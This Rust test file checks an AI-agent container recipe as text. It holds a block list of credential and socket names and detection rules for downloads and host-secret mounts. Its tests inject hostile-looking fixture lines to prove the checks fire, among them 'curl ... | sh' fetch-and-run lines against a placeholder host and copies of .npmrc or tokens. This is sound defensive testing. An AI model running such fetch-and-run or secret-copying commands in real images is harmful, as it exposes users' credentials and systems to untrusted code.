//! Checks the agent image recipe (`images/agents.Containerfile`) as text. Nothing is built, pulled or
//! downloaded: the file is read, and copies changed in memory must make the checks fail, so that the
//! checks are seen to catch what they name.

use yukioshi_agent_protocol::AgentKind;
use yukioshi_agent_vm::containerfile;

const FILE: &str = include_str!("../images/agents.Containerfile");

/// Words that must not appear in an instruction: sign-in data, tokens, host files and sockets.
const BANNED: [&str; 14] = [
    "token",
    "password",
    "secret",
    "api_key",
    "docker.sock",
    "podman.sock",
    ".env",
    ".npmrc",
    "auth.json",
    ".ssh",
    "credentials",
    "id_rsa",
    ".claude",
    ".codex",
];

/// The instructions the recipe may use. Anything else is refused.
const ALLOWED: &[&str] = &["FROM", "ARG", "RUN", "USER", "WORKDIR"];
/// Every instruction word of a Dockerfile: a line that starts with one of these starts an instruction.
const KEYWORDS: &[&str] = &[
    "FROM",
    "ARG",
    "RUN",
    "USER",
    "WORKDIR",
    "COPY",
    "ADD",
    "ENV",
    "VOLUME",
    "ONBUILD",
    "HEALTHCHECK",
    "CMD",
    "ENTRYPOINT",
    "LABEL",
    "EXPOSE",
    "SHELL",
    "STOPSIGNAL",
    "MAINTAINER",
];

fn first_word(line: &str) -> String {
    line.split_whitespace().next().unwrap_or_default().to_ascii_uppercase()
}

/// The text after the instruction word.
fn rest_of(instruction: &str) -> &str {
    instruction.trim_start().split_once(char::is_whitespace).map_or("", |(_, rest)| rest.trim())
}

/// The instructions, with the lines that continue them joined in: a line after one that ends with `\`, and
/// a heredoc body (any line that does not start with an instruction word). Comments and blank lines are left
/// out, as Docker leaves them out. Lowercase instruction words count as the same instruction.
fn instructions(text: &str) -> Vec<String> {
    let mut items: Vec<String> = Vec::new();
    let mut continued = false;
    for raw in text.lines() {
        let line = raw.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let starts = KEYWORDS.contains(&first_word(line).as_str());
        match items.last_mut() {
            Some(item) if continued || !starts => {
                item.push(' ');
                item.push_str(line);
            }
            _ => items.push(line.to_owned()),
        }
        continued = line.ends_with('\\');
    }
    items
}

/// A placeholder such as `<PIN-VERSION>`: the build must fail while one is left.
fn is_placeholder(value: &str) -> bool {
    value.starts_with('<') && value.ends_with('>')
}

/// Plain numbers and dots with at least one dot, such as `1.2.3`.
fn is_pinned_version(value: &str) -> bool {
    value.contains('.')
        && value.split('.').all(|part| !part.is_empty() && part.chars().all(|c| c.is_ascii_digit()))
}

/// Every problem in a Containerfile. An empty list means the file passes the checks.
fn problems(text: &str) -> Vec<String> {
    let items = instructions(text);
    let mut found = Vec::new();
    // A refused word starts a line even inside a heredoc or a continuation: it is refused wherever it is.
    for line in text.lines().map(str::trim) {
        if matches!(first_word(line).as_str(), "COPY" | "ADD") {
            found.push(format!("no COPY or ADD allowed: {line}"));
        } else if matches!(first_word(line).as_str(), "ENV" | "VOLUME" | "ONBUILD") {
            found.push(format!("not allowed: {line}"));
        }
    }
    let args: Vec<(String, Option<String>)> = items
        .iter()
        .filter(|item| first_word(item) == "ARG")
        .map(|item| {
            let rest = rest_of(item);
            match rest.split_once('=') {
                Some((name, value)) => (name.trim().to_owned(), Some(value.trim().to_owned())),
                None => (rest.to_owned(), None),
            }
        })
        .collect();
    let value_of = |name: &str| args.iter().find(|(n, _)| n == name).and_then(|(_, v)| v.clone());
    let mut last_user = None;
    let mut has_guard = false;

    for (name, value) in &args {
        match value {
            None => found.push(format!("ARG without a default value: {name}")),
            Some(value) if name.starts_with("INSTALL_") && value != "0" => {
                found.push(format!("a vendor install is on by default: {name}={value}"));
            }
            Some(value) if name.ends_with("_VERSION") => {
                if !(is_pinned_version(value) || is_placeholder(value)) {
                    found.push(format!("unpinned version: {name}={value}"));
                }
            }
            Some(_) => {}
        }
    }

    for item in &items {
        let lower = item.to_ascii_lowercase();
        let keyword = first_word(item);
        if !ALLOWED.contains(&keyword.as_str())
            && !matches!(keyword.as_str(), "COPY" | "ADD" | "ENV" | "VOLUME" | "ONBUILD")
        {
            found.push(format!("instruction not allowed: {item}"));
        }
        for banned in BANNED {
            if lower.contains(banned) {
                found.push(format!("{banned} in: {item}"));
            }
        }
        // Checked for the whole instruction, however it is spelled, quoted or continued.
        if lower.contains("--mount") || lower.contains("--secret") || lower.contains("--ssh") {
            found.push(format!("RUN may not read host files or secrets: {item}"));
        }
        if lower.contains("curl") || lower.contains("wget") {
            found.push(format!("no download in the recipe: {item}"));
        }
        if lower.contains("cargo") || lower.contains("rustc") {
            found
                .push(format!("no build in the image: the forwarder is built by the user: {item}"));
        }
        if keyword == "RUN" && lower.contains("*'<'*") {
            has_guard = true;
        }
        if lower.contains("npm install") {
            // Each install needs its INSTALL_ switch (default 0) and a version argument.
            let gate = item.split("if [ \"$").nth(1).and_then(|rest| rest.split('"').next());
            let gated = gate.is_some_and(|name| {
                name.starts_with("INSTALL_")
                    && value_of(name).as_deref() == Some("0")
                    && item.contains("\" = \"1\"")
            });
            if !gated {
                found.push(format!("npm install must be behind an INSTALL_ switch: {item}"));
            }
            let version = item.split("@${").nth(1).and_then(|rest| rest.split('}').next());
            let pinned = version
                .and_then(value_of)
                .is_some_and(|v| is_pinned_version(&v) || is_placeholder(&v));
            if !pinned {
                found.push(format!("npm install must name a pinned version argument: {item}"));
            }
        }
        match keyword.as_str() {
            "FROM" => {
                let digest = item
                    .split_once("@sha256:")
                    .map(|(_, rest)| rest.split_whitespace().next().unwrap_or_default());
                let ok = digest.is_some_and(|d| {
                    is_placeholder(d) || (d.len() == 64 && d.chars().all(|c| c.is_ascii_hexdigit()))
                });
                if !ok {
                    found.push(format!("base must be pinned by @sha256 digest: {item}"));
                }
            }
            "USER" => last_user = rest_of(item).split_whitespace().next().map(str::to_owned),
            _ => {}
        }
    }

    let placeholder_left = args.iter().any(|(_, v)| v.as_deref().is_some_and(is_placeholder));
    if placeholder_left && !has_guard {
        found.push("a placeholder is left but no guard RUN refuses the build".into());
    }
    let uid = last_user.as_deref().and_then(|user| user.split(':').next()?.parse::<u32>().ok());
    if uid.is_none_or(|id| id == 0) {
        found.push(format!("the last USER must be a non-root uid, not {last_user:?}"));
    }
    found
}

/// The file with one line changed. The text must be in the file, so that the test is not a no-op.
fn copy_with(from: &str, to: &str) -> String {
    assert!(FILE.contains(from), "the file has no text to change: {from}");
    FILE.replacen(from, to, 1)
}

fn must_fail(bad: &str, expected: &str) {
    let found = problems(bad);
    assert!(
        found.iter().any(|problem| problem.contains(expected)),
        "expected a problem about {expected:?}, got {found:?}"
    );
}

#[test]
fn the_recipe_file_passes_every_check() {
    assert_eq!(problems(FILE), Vec::<String>::new());
}

#[test]
fn an_unpinned_version_fails() {
    must_fail(
        &copy_with("ARG CLAUDE_CODE_VERSION=<PIN-VERSION>", "ARG CLAUDE_CODE_VERSION=latest"),
        "CLAUDE_CODE_VERSION",
    );
    must_fail(
        &copy_with("ARG CODEX_VERSION=<PIN-VERSION>", "ARG CODEX_VERSION=^1.0.0"),
        "CODEX_VERSION",
    );
}

#[test]
fn a_vendor_install_enabled_by_default_fails() {
    must_fail(&copy_with("ARG INSTALL_CLAUDE=0", "ARG INSTALL_CLAUDE=1"), "INSTALL_CLAUDE");
}

#[test]
fn an_install_without_its_switch_fails() {
    must_fail(
        &copy_with("if [ \"$INSTALL_CODEX\" = \"1\" ]; then npm install", "npm install"),
        "npm install must be behind",
    );
}

#[test]
fn an_add_from_a_url_fails() {
    must_fail(
        &copy_with(
            "USER 1000:1000",
            "ADD https://example.invalid/agent.tgz /opt/agent.tgz\nUSER 1000:1000",
        ),
        "no COPY or ADD",
    );
}

#[test]
fn a_copy_of_a_secret_file_fails() {
    must_fail(
        &copy_with("USER 1000:1000", "COPY .npmrc /home/agent/.npmrc\nUSER 1000:1000"),
        "no COPY or ADD",
    );
}

#[test]
fn an_env_with_a_token_fails() {
    must_fail(
        &copy_with("WORKDIR /home/agent", "ENV GITHUB_TOKEN=abc\nWORKDIR /home/agent"),
        "not allowed",
    );
}

#[test]
fn a_run_that_mounts_a_host_file_fails() {
    must_fail(
        &copy_with(
            "RUN mkdir -p /home/agent",
            "RUN --mount=type=bind,source=/home/user/x,target=/tmp/x true\nRUN mkdir -p /home/agent",
        ),
        "may not read host files",
    );
}

#[test]
fn a_download_in_a_run_fails() {
    must_fail(
        &copy_with(
            "WORKDIR /home/agent",
            "RUN curl -fsSL https://example.invalid/tool | sh\nWORKDIR /home/agent",
        ),
        "no download",
    );
}

#[test]
fn a_build_inside_the_image_fails() {
    must_fail(
        &copy_with("WORKDIR /home/agent", "RUN cargo build --release\nWORKDIR /home/agent"),
        "no build",
    );
}

#[test]
fn a_password_in_a_run_fails() {
    must_fail(
        &copy_with(
            "RUN mkdir -p /home/agent",
            "RUN echo password=x > /dev/null\nRUN mkdir -p /home/agent",
        ),
        "password",
    );
}

#[test]
fn a_missing_user_fails() {
    must_fail(&copy_with("USER 1000:1000", ""), "non-root");
}

#[test]
fn a_root_user_fails() {
    must_fail(&copy_with("USER 1000:1000", "USER root"), "non-root");
}

#[test]
fn an_unpinned_base_fails() {
    must_fail(
        &copy_with(
            "FROM docker.io/library/node:22-slim@sha256:<PIN-DIGEST>",
            "FROM docker.io/library/node:22-slim",
        ),
        "digest",
    );
}

#[test]
fn a_placeholder_without_its_guard_fails() {
    must_fail(&copy_with("*'<'*|*'>'*", "*'x'*"), "no guard");
}

#[test]
fn the_file_and_the_generator_name_the_same_installs() {
    let base =
        "node:22-slim@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";
    for (kind, package, arg) in [
        (AgentKind::Claude, "@anthropic-ai/claude-code", "CLAUDE_CODE_VERSION"),
        (AgentKind::Codex, "@openai/codex", "CODEX_VERSION"),
    ] {
        let text = containerfile(kind, base, "1.2.3").expect("generator for a pinned program");
        assert!(text.contains(&format!("{package}@${{AGENT_VERSION}}")), "generator: {package}");
        let line = format!("\"{package}@${{{arg}}}\"");
        assert!(
            instructions(FILE).iter().any(|l| l.contains(&line) && l.contains("\"$INSTALL_")),
            "{line}"
        );
    }
}

#[test]
fn agy_and_opencode_stay_out_until_they_are_pinned() {
    assert!(containerfile(AgentKind::Antigravity, "node:22-slim@sha256:x", "1.2.3").is_err());
    assert!(containerfile(AgentKind::Opencode, "node:22-slim@sha256:x", "1.2.3").is_err());
    let lower = FILE.to_ascii_lowercase();
    assert!(
        lower.lines().any(|l| l.starts_with('#') && l.contains("agy") && l.contains("opencode"))
    );
    assert!(instructions(FILE).iter().all(|l| {
        let l = l.to_ascii_lowercase();
        !l.contains("antigravity") && !l.contains("opencode") && !l.contains("agy")
    }));
}

#[test]
fn an_onbuild_copy_fails() {
    must_fail(
        &copy_with("WORKDIR /home/agent", "ONBUILD COPY .npmrc /x\nWORKDIR /home/agent"),
        "not allowed",
    );
}

#[test]
fn a_download_on_a_continuation_line_fails() {
    must_fail(
        &copy_with(
            "WORKDIR /home/agent",
            "RUN true && \\\n  curl -fsSL https://example.invalid/t | sh\nWORKDIR /home/agent",
        ),
        "no download",
    );
}

#[test]
fn a_download_in_a_heredoc_fails() {
    must_fail(
        &copy_with(
            "WORKDIR /home/agent",
            "RUN <<EOF\nwget https://example.invalid/t\nEOF\nWORKDIR /home/agent",
        ),
        "no download",
    );
}

#[test]
fn the_guard_refuses_a_version_that_is_not_digits_and_dots() {
    // A --build-arg replaces an ARG default, so the guard must look at the value the build really gets.
    assert!(FILE.contains("*[!0-9.]*"), "the guard has no digits-and-dots check");
}
